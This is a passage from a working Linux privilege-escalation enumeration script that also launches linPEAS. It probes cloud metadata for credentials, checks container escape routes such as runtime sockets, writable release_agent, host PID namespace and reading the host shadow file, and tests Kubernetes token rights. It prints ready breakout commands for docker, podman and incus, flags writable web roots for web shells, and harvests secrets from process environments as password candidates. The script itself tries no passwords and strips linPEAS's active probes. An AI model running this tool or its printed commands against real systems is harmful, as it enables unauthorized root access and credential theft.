    if have curl; then
      T 3 curl -s -m 2 http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null | grep -q . && hi 'Cloud metadata' "AWS IMDSv1 role credentials are reachable: curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>"
      T 3 curl -s -m 2 -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/ 2>/dev/null | grep -q . && hi 'Cloud metadata' "GCP metadata is reachable: curl -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token"
    fi;;
  *) det "not a cloud host (virt: $VV): the metadata address is not probed";;
esac

sec "15. Containers"
CT=
[ -f /.dockerenv ] && CT=docker; [ -f /run/.containerenv ] && CT=podman
[ -z "$CT" ] && grep -qsaE 'docker|kubepods|containerd|lxc' /proc/1/cgroup && CT=$(grep -oaE 'docker|kubepods|containerd|lxc' /proc/1/cgroup | head -1)
[ -z "$CT" ] && [ -r /proc/1/environ ] && CT=$(cat /proc/1/environ 2>/dev/null | tr '\000' '\n' | sed -n 's/^container=//p')
if [ -n "$CT" ]; then
  mid "this shell is inside a container ($CT): root here is not root on the host"
  det "$(grep -E '^(NoNewPrivs|Seccomp):' /proc/self/status 2>/dev/null | tr '\t\n' '  ')(NoNewPrivs 0: SUID files still work here)"
  ls /dev/sd? /dev/vd? /dev/nvme?n? /dev/xvd? >/dev/null 2>&1 && hi 'Privileged container' "host disks are visible in the container (privileged): mount /dev/<disk> /mnt"
  case $ce in *3fffffffff|*1ffffffffff|*ffffffffff) hi 'Privileged container' "the container has every capability (CapEff $ce): cgroup release_agent, mount the host disk, nsenter";; esac
  for f in /proc/sys/kernel/core_pattern /proc/sys/kernel/modprobe /sys/kernel/uevent_helper /proc/sysrq-trigger; do [ -w "$f" ] && hi 'Writable kernel helper' "$f is writable from the container: the host kernel runs what you put there"; done
  awk '$3 ~ /^(ext[234]|xfs|btrfs|zfs)$/ && $2 !~ /^\/etc\/(hosts|hostname|resolv[.]conf)$/ {print $1, $2}' /proc/mounts 2>/dev/null | while read -r dv mp; do
    if [ -w "$mp" ]; then hi 'Host folder in the container' "host folder mounted writable in the container: $mp (from $dv)"; else mid "host folder mounted in the container: $mp (from $dv)"; fi
  done
  # a runtime socket inside the container: talk to it and start a privileged container on the host
  for s in /var/run/docker.sock /run/docker.sock /run/containerd/containerd.sock /var/run/crio/crio.sock /run/podman/podman.sock; do
    [ -S "$s" ] && hi 'Container socket' "a container runtime socket is inside the container: $s  -> start a host container: curl --unix-socket $s, or the docker/ctr client, with -v /:/host"
  done
  # host PID namespace: pid 1 is not the container entrypoint and host processes are visible
  if [ "$(readlink /proc/1/exe 2>/dev/null)" != "" ] && grep -qsE '/(systemd|init)$' /proc/1/cmdline 2>/dev/null || [ "$(ls /proc | grep -cE '^[0-9]+$')" -gt 50 ]; then
    grep -qa 'hostPID\|pid.*host' /dev/null 2>/dev/null; [ -r /proc/1/root/etc/shadow ] && hi 'Host PID namespace' "host PID namespace shared: /proc/1/root is the host filesystem (cat /proc/1/root/etc/shadow), and nsenter -t 1 -m -u -n -i sh when you hold CAP_SYS_ADMIN"
  fi
  # cgroup v1 release_agent and binfmt_misc: a writable one runs a program on the host as root
  for cg in /sys/fs/cgroup /sys/fs/cgroup/*/; do [ -w "$cg/release_agent" ] && hi 'cgroup release_agent' "cgroup release_agent is writable ($cg/release_agent): the classic notify_on_release host breakout"; done
  [ -w /proc/sys/fs/binfmt_misc/register ] && hi 'binfmt_misc register' "/proc/sys/fs/binfmt_misc/register is writable: register an interpreter the host runs"
  awk '$2 == "/sys/fs/cgroup" || $2 == "/proc/sys" { if ($0 ~ /[ ,]rw[ ,]/) print $2 }' /proc/mounts 2>/dev/null | while read -r m; do mid "$m is mounted read-write in the container: look for a release_agent or a sysctl breakout"; done
  grep -qiE 'unconfined' /proc/self/attr/current 2>/dev/null && mid "AppArmor is unconfined in this container"
  # Kubernetes: the service account token and what it is allowed to do
  KT=/run/secrets/kubernetes.io/serviceaccount/token
  if [ -r "$KT" ]; then
    mid "Kubernetes service account token: $KT"
    if have curl && [ -n "$KUBERNETES_SERVICE_HOST" ]; then
      ka=$(T 5 curl -sk -H "Authorization: Bearer $(cat "$KT")" "https://$KUBERNETES_SERVICE_HOST:${KUBERNETES_SERVICE_PORT:-443}/api" 2>/dev/null | head -c 100)
      [ -n "$ka" ] && mid "the API answers this token: kubectl auth can-i --list (create pods = mount the host node)"
    fi
    have kubectl && T 5 kubectl auth can-i create pods >/dev/null 2>&1 && hi 'Kubernetes pod create' "this service account may create pods: schedule a pod that mounts the host node / (hostPath /)"
  fi
  cat /proc/1/environ 2>/dev/null | tr '\000' '\n' | grep -iE 'pass|secret|token|key' | while read -r l; do mid "container start environment: $l"; cand "the container start environment" "${l#*=}"; done
else
  # a rootless engine (docker rootless, podman as a plain user, the incus-user project) maps container root to your own uid: no route
  if have docker && T 8 docker ps >/dev/null 2>&1 </dev/null; then
    if T 8 docker info -f '{{.SecurityOptions}}' 2>/dev/null </dev/null | grep -q rootless; then mid "docker works for this user, rootless: root in a container is your own uid on the host, not a route"
    else hi 'Group docker' "docker works for this user: docker run -v /:/mnt --rm -it \$(docker images -q | head -1) chroot /mnt sh"; fi
  fi
  have lxc && T 8 lxc list >/dev/null 2>&1 </dev/null && hi 'Group lxd' "lxc works for this user: privileged container with / mounted"
  if have podman && T 8 podman ps >/dev/null 2>&1 </dev/null; then
    if [ "$(T 8 podman info --format '{{.Host.Security.Rootless}}' 2>/dev/null </dev/null)" = false ]; then hi 'Rootful podman' "podman runs rootful for this user: podman run --privileged -v /:/mnt --rm -it <image> chroot /mnt sh"
    else mid "podman works for this user, rootless: root in a container is your own uid on the host, not a route"; fi
  fi
  if have incus && T 8 incus list >/dev/null 2>&1 </dev/null; then
    if inlist incus-admin "$mygroups" || [ -w /var/lib/incus/unix.socket ]; then hi 'Group lxd' "incus works for this user: incus launch <image> x -c security.privileged=true, add a disk device source=/ "
    else mid "incus works for this user through the incus-user project: privileged containers and host disks are refused there, not a route"; fi
  fi
  have machinectl && T 5 machinectl list >/dev/null 2>&1 </dev/null && inlist root "$(machinectl list 2>/dev/null)" && mid "machinectl: a machine may give a root shell (machinectl shell root@<name>) if polkit allows it"
  # /run/user/UID/podman/podman.sock is your own rootless podman: only the root socket counts
  s=/run/podman/podman.sock; [ -S "$s" ] && [ -w "$s" ] && hi 'Container socket' "you can write the podman socket $s: curl --unix-socket $s to start a privileged container"
  cn=$(ip -o -4 addr 2>/dev/null | awk '$2 ~ /^(docker|br-|lxc|lxd|cni|veth|virbr)/ {print $2, $4}' | sort -u | awk '{ o = o (NR > 1 ? ", " : "") $0 } END { print o }'); [ -n "$cn" ] && inf "container or VM networks: $cn"
fi

sec "16. Files and folders a fresh install does not have"
for e in /* /.[!.]*; do
  [ -e "$e" ] || continue
  case $e in /bin|/boot|/dev|/etc|/home|/lib|/lib32|/lib64|/libx32|/lost+found|/media|/mnt|/opt|/proc|/root|/run|/sbin|/snap|/srv|/sys|/tmp|/usr|/var|/cdrom|/initrd.img*|/vmlinuz*|/swapfile|/swap.img|/.dockerenv|/.cache|/.autorelabel) ;; *) grep -q "^$e " /proc/swaps 2>/dev/null || mid "in /: $(ls -ld "$e" 2>/dev/null)";; esac
done
# says nothing: a folder you can read that is empty, and a web root that holds only the web server's start page
dull() {
  [ -d "$1" ] && [ ! -L "$1" ] && [ -r "$1" ] || return 1
  if [ "$1" = /var/www/html ]; then [ -z "$(ls -A "$1" 2>/dev/null | grep -vxE 'index[.]html|index[.]nginx-debian[.]html|index[.]lighttpd[.]html' | head -1)" ]
  else [ -z "$(ls -A "$1" 2>/dev/null | head -1)" ]; fi
}
for d in /opt /srv /mnt /media /usr/local/bin /usr/local/sbin /usr/local/src /usr/local/etc /var/www /var/opt /backup /backups /data /app; do
  [ -d "$d" ] || continue
  : > "$W/ls"
  for x in "$d"/* "$d"/.[!.]*; do
    [ -e "$x" ] || [ -L "$x" ] || continue
    dull "$x" || ls -ld "$x" 2>/dev/null >> "$W/ls"
  done
  n=$(wc -l < "$W/ls"); [ "$n" -gt 0 ] || continue
  mid "$d holds $(( n + 0 )) entries:"; rows 10 < "$W/ls"
done
# web roots: who owns them, and which account the web server runs as
WR=$( { grep -rhsiE '^[[:space:]]*(DocumentRoot|root)[[:space:]]+["/]' /etc/apache2 /etc/httpd /etc/nginx /usr/local/etc/nginx /usr/local/etc/apache24 /opt/lampp/etc 2>/dev/null | awk '{print $2}' | tr -d '";'; printf '%s\n' /var/www/html /srv/www/htdocs /usr/share/nginx/html /opt/lampp/htdocs; } | sort -u)
WU=$(awk -F '\t' '$1 != "root" && $2 ~ /(apache2|httpd|nginx|php-fpm|lighttpd|gunicorn|uwsgi|tomcat|caddy)/ {print $1}' "$W/psx" | sort -u | tr '\n' ' ')
for d in $WR; do
  [ -d "$d" ] || continue
  o=$(ls -ld "$d" 2>/dev/null | awk '{print $3 ":" $4}')
  if [ -w "$d" ] && [ "$myuid" != 0 ]; then
    if [ -n "$WU" ]; then hi 'Writable web root' "you can write the web root $d ($o) and the web server runs as $WU: a web shell there runs as that account"
    else mid "you can write the web root $d ($o)"; fi
  else inf "web root $d ($o)${WU:+, web server account: $WU}"; fi
done
T 60 find /etc /opt /srv /home /root /var/www /var/backups /var/spool /usr/local /mnt /data /app /backup -type f -mmin -15 ! -path "$HOME/.cache/*" ! -path '*/.mozilla/*' ! -path '*/.config/*' 2>/dev/null | grep -vE '/[.]lc[.][0-9]+/|/lincheck|/linpeas' | cap 25 > "$W/chg"
[ -s "$W/chg" ] && { inf "-- files changed in the last 15 minutes (something is writing them now):"; rows 8 < "$W/chg"; }
ls -A /var/backups 2>/dev/null | grep -vE '^(alternatives[.]tar|apt[.]extended_states|dpkg[.](arch|diversions|statoverride|status)|group[.]bak|gshadow[.]bak|passwd[.]bak|shadow[.]bak)' | while read -r f; do mid "in /var/backups: $(ls -ld "/var/backups/$f" 2>/dev/null)"; done
: > "$W/tmpl"
for d in /tmp /var/tmp /dev/shm; do
  ls -lA "$d" 2>/dev/null | awk -v me="$me" 'NR > 1 && $3 != me' | grep -vE 'systemd-private|[.](X11|ICE|font|XIM|Test)-unix|snap-private|vmware-root|VMwareDnD|[.]X[0-9]+-lock|sem[.]haveged_sem|[.]lc[.][0-9]+' | cap 25 | sed "s#^#$d: #" >> "$W/tmpl"
done
[ -s "$W/tmpl" ] && { inf "-- in /tmp, /var/tmp and /dev/shm, not yours:"; rows 8 < "$W/tmpl"; }
# programs and units that no package owns
if [ "$PKG" = 1 ]; then
  T 60 find /usr/bin /usr/sbin /bin /sbin /usr/lib/systemd/system /lib/systemd/system /etc/cron.d /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly /etc/init.d /etc/profile.d /etc/sudoers.d /etc/update-motd.d /etc/logrotate.d -maxdepth 1 -type f 2>/dev/null | umap | sort -u > "$W/have"
  comm -23 "$W/have" "$PL.s" | grep -vE '/[.]placeholder$|/README$' | cap 60 | while read -r f; do
    r=$f; [ -e "$r" ] || r=/usr$f
    mid "no package owns $(ls -ld "$r" 2>/dev/null)"; case $f in */bin/*|*/sbin/*) chk "$r" "unpackaged program" </dev/null;; esac
  done
else det "no package database: the ownership check is skipped"; fi

sec "17. Password candidates (every secret found and where it came from; the script tries none)"
# The script tries no password: no su, no sudo -S, no ssh with a secret it found. It lists each one with its source and the accounts with a
# shell, and the try is yours to type. The lines above already name the likely account of a password (next to an account name, in a file
# of that account, on a command line of that account)
SPU=$(printf '%s\n' root $SHUSERS | sort -u | grep -vxF "$me" | tr '\n' ' ')
n=$( [ -f "$W/candp" ] && wc -l < "$W/candp" || echo 0 ); n=$(( n + 0 ))
if [ "$myuid" = 0 ]; then :
elif [ "$n" -gt 0 ]; then
  mid "$n candidate passwords found, none tried by this script. Try each by hand, the likely account first: su <account>  (accounts with a shell: ${SPU% })"
  sort -u "$W/cand" | awk -F '\t' '{print $1 "   (" $2 ")"}' | rows 20
  inf "your own sudo may take one of them: sudo -l. With no su on the host: ssh <account>@localhost"
  if [ -n "$FL" ]; then mid "a wrong password counts against the account here ($FL): try the likely pairs only"
  else inf "one more try per account by hand: the empty password and the account name"; fi
else inf "no candidate password collected. One try per account by hand: the empty password and the account name (accounts with a shell: ${SPU% })"; fi

# what each other account with a shell owns outside its home: where that account works (a web root, a script folder, a backup).
# A file of it that you can read is a way to that account. One find for all of them, and only the top of each tree is shown
if [ "$myuid" != 0 ]; then
  UX=; UN=; hn=0
  for u in $SHUSERS; do
    [ "$u" = "$me" ] || [ "$u" = root ] && continue
    hn=$(( hn + 1 )); [ "$hn" -gt 12 ] && break
    UX="$UX -o -user $u"
    case $u in admin|user|test|guest|backup|git|mysql|postgres|oracle|ftp|www|info|support|monitor|service|web|dev|ubuntu|debian|kali|vagrant) ;; ?|??|???) ;; *) UN="$UN|$u";; esac
  done
  if [ -n "$UX" ]; then
    sec "18. Files of the other accounts outside their home"
    set -f
    T 120 find / \( $PR -o -path /tmp -o -path /var/tmp -o -path /dev/shm -o -path /var/mail -o -path /var/spool/mail \) -prune -o \( ${UX# -o } \) -exec ls -ld {} + 2>/dev/null > "$W/hunt"
    set +f
    awk -F: '{print $1 "\t" $6}' /etc/passwd 2>/dev/null > "$W/homes"
    tops "$W/hunt" | awk -F '\t' -v hf="$W/homes" '
      BEGIN { while ((getline l < hf) > 0) { split(l, a, "\t"); H[a[1]] = a[2] } }
      { h = H[$1]; if (h != "" && h != "/" && ($2 == h || index($2, h "/") == 1)) next; print }' > "$W/hunt2"
    for u in $(cut -f1 "$W/hunt2" | sort -u); do
      n=$(awk -F '\t' -v u="$u" '$1 == u' "$W/hunt2" | wc -l)
      mid "$u owns $(( n + 0 )) files or folders outside its home (r = you can read it, w = you can write it, - = neither):"
      awk -F '\t' -v u="$u" '$1 == u {print $2}' "$W/hunt2" | while read -r p; do
        k=; [ -r "$p" ] && k=r; [ -w "$p" ] && k="${k}w"; printf '%-2s %s\n' "${k:--}" "$(ls -ld "$p" 2>/dev/null)"
      done | sort -r | rows 8
    done
    [ -s "$W/hunt2" ] || det "the other accounts with a shell own nothing outside their home"
    # files that name one of those accounts: a password for it may stand next to the name. Names that are everyday words are left out
    if [ -n "$UN" ]; then
      T 90 grep -rsIowE -- "(${UN#|})" /etc /opt /srv /var/www /var/backups /usr/local /home 2>/dev/null | awk -F: '!s[$1 ":" $NF]++' | grep -vE "$NOISE|^/etc/(passwd|group|shadow|gshadow|subuid|subgid|aliases|sudoers|login[.]defs)-?:|^/etc/(sudoers[.]d|pam[.]d|security|ssh|X11|lightdm|gdm3?|sddm[.]conf[.]d)/|^/home/[^/]*/[.](bash_history|cache|local|config|mozilla|viminfo|zsh_history)" | awk -F: -v home="$HOME" '
        { u = $NF; f = $0; sub(/:[^:]*$/, "", f); if (index(f, "/home/" u "/") == 1 || (home != "" && index(f, home "/") == 1)) next
          if (!(f in N)) O[++n] = f; N[f] = N[f] (N[f] == "" ? "" : ", ") u }
        END { for (i = 1; i <= n; i++) print O[i] "   (names: " N[O[i]] ")" }' | cap 40 > "$W/hnames"
      [ -s "$W/hnames" ] && { inf "-- files that name another account (read them: a password for it may stand there):"; rows 10 < "$W/hnames"; }
    fi
  fi
fi
}

# ---- linPEAS: the copy appended to this file, or linpeas.sh next to it ----
# linPEAS holds checks that act: a probe that triggers a kernel bug on a test file (Copy Fail), a cgroup mount test inside a container,
# MySQL and PostgreSQL logins with default passwords, su tries (those only with its option -a). lpsafe writes a copy without them:
# the call of each such check becomes a line that says so. The script starts that copy, with no option that tries passwords.
# LPACT finds such a call in any form (not the line that defines the function). A form that lpsafe does not know stays in the copy,
# LPACT still finds it, and linPEAS is not started.
LPACT="(^|[;&|[:space:]])(checkCopyFail|checkProcSysBreakouts)([[:space:]]+[^([:space:]]|[[:space:]]*\$|[;&|])|^[[:space:]]*su_brute_user_num[[:space:]]+[^([:space:]]|\\\$\\(mysqladmin -uroot|\\\$\\(timeout [0-9]+ psql -U "
lpsafe() {   # lpsafe < linPEAS > the copy that only reads
  sed -e 's/^\([[:space:]]*\)checkCopyFail[[:space:]]*$/\1echo "switched off by lincheck: this check runs a probe of the bug. Kernel: $(uname -r)"/' \
      -e 's/^\([[:space:]]*\)checkCopyFail[[:space:]][[:space:]]*[^([:space:]].*$/\1echo "switched off by lincheck: this check runs a probe of the bug. Kernel: $(uname -r)"/' \
      -e 's/^\([[:space:]]*\)checkProcSysBreakouts[[:space:]]*$/\1echo "switched off by lincheck: this check mounts a cgroup to test it"/' \
      -e 's/^\([[:space:]]*\)checkProcSysBreakouts[[:space:]][[:space:]]*[^([:space:]].*$/\1echo "switched off by lincheck: this check mounts a cgroup to test it"/' \
      -e 's/^\([[:space:]]*\)su_brute_user_num[[:space:]][[:space:]]*[^([:space:]].*$/\1:/' \
      -e 's/\$(mysqladmin -uroot[^()]*)/""/g' \
      -e 's/\$(timeout [0-9][0-9]* psql -U [^()]*([^()]*)[^()]*)//g' \
      -e 's/\$(timeout [0-9][0-9]* psql -U [^()]*)//g'
}
lpstart() {
  LPOUT=; LPPID=
  [ "$NOLP" = 1 ] && return
  LP=; SELF=$0; case $SELF in */*) ;; *) SELF=./$SELF;; esac
  if [ -f "$SELF" ] && grep -q '^#__LINPEAS__$' "$SELF" 2>/dev/null; then sed '1,/^#__LINPEAS__$/d' "$SELF" > "$W/lp.raw"; LP=$W/lp.raw
  else for c in "${SELF%/*}/linpeas.sh" ./linpeas.sh /tmp/linpeas.sh /dev/shm/linpeas.sh; do [ -f "$c" ] && { LP=$c; break; }; done; fi
  if [ -z "$LP" ]; then inf "no linPEAS found (put linpeas.sh next to this script)"; return; fi
  lpn=$(grep -cE "$LPACT" "$LP" 2>/dev/null)
  lpsafe < "$LP" > "$W/lp.sh"; rm -f "$W/lp.raw"; LP=$W/lp.sh
  if grep -qE "$LPACT" "$LP" 2>/dev/null || [ ! -s "$LP" ]; then inf "linPEAS not started: its copy without the checks that act could not be written"; return; fi
  inf "linPEAS: $(( lpn + 0 )) lines of checks that act are switched off in this run (bug probe, mount test, database logins, su tries)"
  LPOUT=$OUT/linpeas-$(hostname 2>/dev/null).txt
  # linPEAS runs with no terminal: its plain "sudo -l" would stop on the password prompt and never return.
  # It starts through a sub-shell, so it is not a child of this script and kill -0 tells when it has ended.
  # The sub-shell moves its own output to the file first: no copy of this script's output pipe stays open in linPEAS.
  : > "$W/lp.pid"
  ( exec > "$LPOUT" 2>&1 </dev/null
    NTX sh -c 'unset SUDO_ASKPASS SSH_ASKPASS; echo $$ > "$0"; exec sh "$@"' "$W/lp.pid" "$LP" & )
  i=0; while [ ! -s "$W/lp.pid" ] && [ "$i" -lt 30 ]; do sleep 0.1 2>/dev/null || { sleep 1; i=$(( i + 9 )); }; i=$(( i + 1 )); done
  read -r LPPID < "$W/lp.pid"
  if [ -z "$LPPID" ]; then inf "linPEAS did not start: run it by hand (sh $LP > $LPOUT)"; return; fi
  trap 'lpstop; exit 130' INT TERM HUP
  inf "linPEAS started in the background (pid $LPPID), output: $LPOUT  (read it with less -r)"
  [ "$NOTTY" = 1 ] || inf "no setsid, perl or python3 here: linPEAS shares this terminal. If a password prompt shows and nothing moves, press Enter three times"
}
lpstop() {   # stop linPEAS and everything it started
  [ -n "$LPPID" ] || return 0
  if [ "$NOTTY" = 1 ]; then
    # linPEAS leads its own process group. dash takes "kill -TERM -PID", POSIX wants "kill -s TERM -- -PID": try both
    kill -TERM "-$LPPID" 2>/dev/null || kill -s TERM -- "-$LPPID" 2>/dev/null; sleep 1
    kill -KILL "-$LPPID" 2>/dev/null || kill -s KILL -- "-$LPPID" 2>/dev/null
  else kill -TERM "$LPPID" 2>/dev/null; sleep 1; fi
  kill -0 "$LPPID" 2>/dev/null && inf "linPEAS (pid $LPPID) did not stop: kill -9 $LPPID"
  return 0
}
lpat() {   # the linPEAS section that is being written now
  tail -c 30000 "$LPOUT" 2>/dev/null | grep -a "$BX" | tail -1 | sed "s/$ESC\[[0-9;]*m//g; s/^[^A-Za-z0-9]*//; s/[^A-Za-z0-9)]*$//" | cut -c1-70
}
lpwait() {   # wait for linPEAS, never without a sign of life and never without an end
  LPQ=${LCQ:-300}
  if kill -0 "$LPPID" 2>/dev/null; then
    inf "linPEAS is still running, waiting for it: $LPOUT"
    inf "one line a minute shows where it is. Ctrl+C stops the wait and linPEAS, what it wrote stays in the file"
  fi
  t=0; quiet=0; last=
  while kill -0 "$LPPID" 2>/dev/null; do
    sleep 5; t=$(( t + 5 ))
    sz=$(wc -c < "$LPOUT" 2>/dev/null); sz=$(( ${sz:-0} + 0 ))
    if [ "$sz" = "$last" ]; then quiet=$(( quiet + 5 )); else quiet=0; last=$sz; fi
    if [ "$quiet" -ge "$LPQ" ]; then
      mid "linPEAS wrote nothing for $LPQ seconds, at: $(lpat). Stopping it. What it wrote: less -r $LPOUT"; lpstop; return
    fi
    [ $(( t % 60 )) = 0 ] && inf "  waited $(( t / 60 )) min, linPEAS output $(( sz / 1024 )) KB, at: $(lpat)"
  done
  inf "linPEAS finished: less -r $LPOUT"
}

# ---- process watch: what other accounts start while we wait (a cron that only root can read shows up here) ----
wp() {   # wp PID: note the command line when the process belongs to another account
  [ -r "/proc/$1/status" ] || return 1
  u=; { while read -r k v r; do [ "$k" = Uid: ] && { u=$v; break; }; done < "/proc/$1/status"; } 2>/dev/null
  [ -n "$u" ] && [ "$u" != "$myuid" ] || return 1
  c=$( { tr '\000' ' ' < "/proc/$1/cmdline"; } 2>/dev/null); [ -n "$c" ] && printf '%s\t%s\n' "$u" "$c" >> "$W/new"
  return 0
}
watch() {
  [ "$WATCH" = 0 ] || [ "$myuid" = 0 ] && return
  sec "19. Process watch, $WATCH seconds"
  $PSC 2>/dev/null | awk 'NR > 1 && $4 !~ /^\[/ {$1 = $2 = $3 = ""; sub(/^ +/, ""); sub(/ +$/, ""); print}' | sort -u > "$W/base"
  : > "$W/new"; end=$(( $(date +%s) + WATCH )); prev=
  [ -r /proc/loadavg ] && read -r a b c d prev < /proc/loadavg
  if [ -n "$prev" ]; then
    # /proc/loadavg ends with the newest PID: every PID between two reads is a process that just started.
    # The loop has no sleep, so it holds one CPU core for the watch time and sees jobs that live a few milliseconds.
    i=0; pend=
    while :; do
      read -r a b c d cur < /proc/loadavg; [ -n "$cur" ] || break
      # second look at the PIDs of the round before: by now they show their own command, not a copy of the parent
      for p in $pend; do wp "$p"; done; pend=
      if [ "$cur" != "$prev" ]; then
        [ "$cur" -lt "$prev" ] && prev=0
        [ $(( cur - prev )) -gt 400 ] && prev=$(( cur - 400 ))
        p=$prev; while [ "$p" -lt "$cur" ]; do p=$(( p + 1 )); wp "$p" && pend="$pend $p"; done
        prev=$cur
      fi
      i=$(( i + 1 )); [ "$i" -ge 20000 ] && { i=0; [ "$(date +%s)" -ge "$end" ] && break; }
    done
  else
    while [ "$(date +%s)" -lt "$end" ]; do
      $PSC 2>/dev/null | awk -v me="$me" 'NR > 1 && $1 != me && $4 !~ /^\[/ {u = $1; $1 = $2 = $3 = ""; sub(/^ +/, ""); print u "\t" $0}' >> "$W/new"
      sleep 0.25 2>/dev/null || sleep 1
    done
  fi
  awk -F: '{print $3 "\t" $1}' /etc/passwd 2>/dev/null > "$W/uidmap"
  awk -F '\t' -v base="$W/base" -v um="$W/uidmap" '
    BEGIN { while ((getline l < base) > 0) b[l] = 1; while ((getline l < um) > 0) { split(l, x, "\t"); name[x[1]] = x[2] } }
    { c = $2; sub(/ +$/, "", c); if (c == "" || (c in b)) next
      # not a job: a systemd child before it runs its program "(udev-worker)", and helpers that the kernel and udev start
      if (c ~ /^\(.*\)$/ || c ~ /^(\/usr)?\/s?bin\/modprobe -q -- / || c ~ /^\/sbin\/request-key / || c ~ /^(\/usr)?\/lib\/systemd\/systemd-(udevd|userwork|cgroups-agent|sleep|coredump|rfkill|backlight)/) next
      k = ((($1) in name) ? name[$1] : $1) "\t" c; n[k]++ }
    END { for (k in n) print n[k] "\t" k }' "$W/new" | sort -t "$TAB" -k2 > "$W/newp"
  if [ -s "$W/newp" ]; then
    while IFS="$TAB" read -r c u a; do
      csec "$u" "$a"
      mid "new process of $u (seen $c times): $(printf '%s' "$a" | cut -c1-220)"
      pin "$a" "job of $u" </dev/null
    done < "$W/newp"
  else det "no other account started a process in $WATCH seconds (for a longer watch: pspy64)"; fi
}

summary() {
  sec "Summary"
  n=$(awk '!s[$0]++' "$W/hi" | wc -l)
  if [ "$n" -gt 0 ]; then printf '%s%s routes to try, in the order found:%s\n' "$cR" "$n" "$c0"; awk '!s[$0]++ {printf "  %2d. %s\n", ++i, $0}' "$W/hi"
    inf "the words in [ ] after the tag are the type: search them in your notes for the how-to"
  else inf "no direct route flagged"; fi
  inf "then: the $(( $(wc -c < "$W/nm") )) [+] lines above$([ -s "$W/nk" ] && printf ', then the [k] lines (last resort)')$([ -n "$LPPID" ] && printf ', then the linPEAS output')"
  printf '%s\n' "$EM"
  inf "every password you find: try it by hand for each account with a shell (su, ssh), and for $me itself: sudo -l"
  [ -n "$LOG" ] && inf "this report: $LOG"
  [ -n "$LISTS" ] && inf "every long list: $LISTS"
  [ -n "$LPPID" ] && lpwait
}

# every line goes to the lists file. A line without the detail mark goes to the screen and the report too.
# A section header waits for its first line: a section with nothing to show is named in the summary instead
show() { printf '%s\n' "$1"; [ -n "$LOG" ] && printf '%s\n' "$1" >> "$LOG"; }
emit() {
  trap '' INT
  pend=; empty=
  while IFS= read -r l; do
    case $l in
      "$DM"*) [ -n "$LISTS" ] && printf '%s\n' "${l#?}" >> "$LISTS"; continue;;
      "$EM"*) [ -n "$empty" ] || continue; l="     nothing found in: $empty";;
    esac
    [ -n "$LISTS" ] && printf '%s\n' "$l" >> "$LISTS"
    [ -n "$l" ] || continue
    case $l in
      "${cB}==== "*" ===="*)
        if [ -n "$pend" ]; then t=${pend#*==== }; t=${t% ====*}; t=${t#*. }; t=${t%% (*}; empty="${empty:+$empty; }$t"; fi
        pend=$l; continue;;
    esac
    if [ -n "$pend" ]; then show ''; show "$pend"; pend=; fi
    show "$l"
  done
}
LOG=$OUT/lincheck-$(hostname 2>/dev/null).txt; LISTS=$OUT/lincheck-$(hostname 2>/dev/null)-lists.txt
( : > "$LOG" ) 2>/dev/null || LOG=
( : > "$LISTS" ) 2>/dev/null || LISTS=
{ main; lpstart; watch; summary; } 2>&1 | emit
exit 0
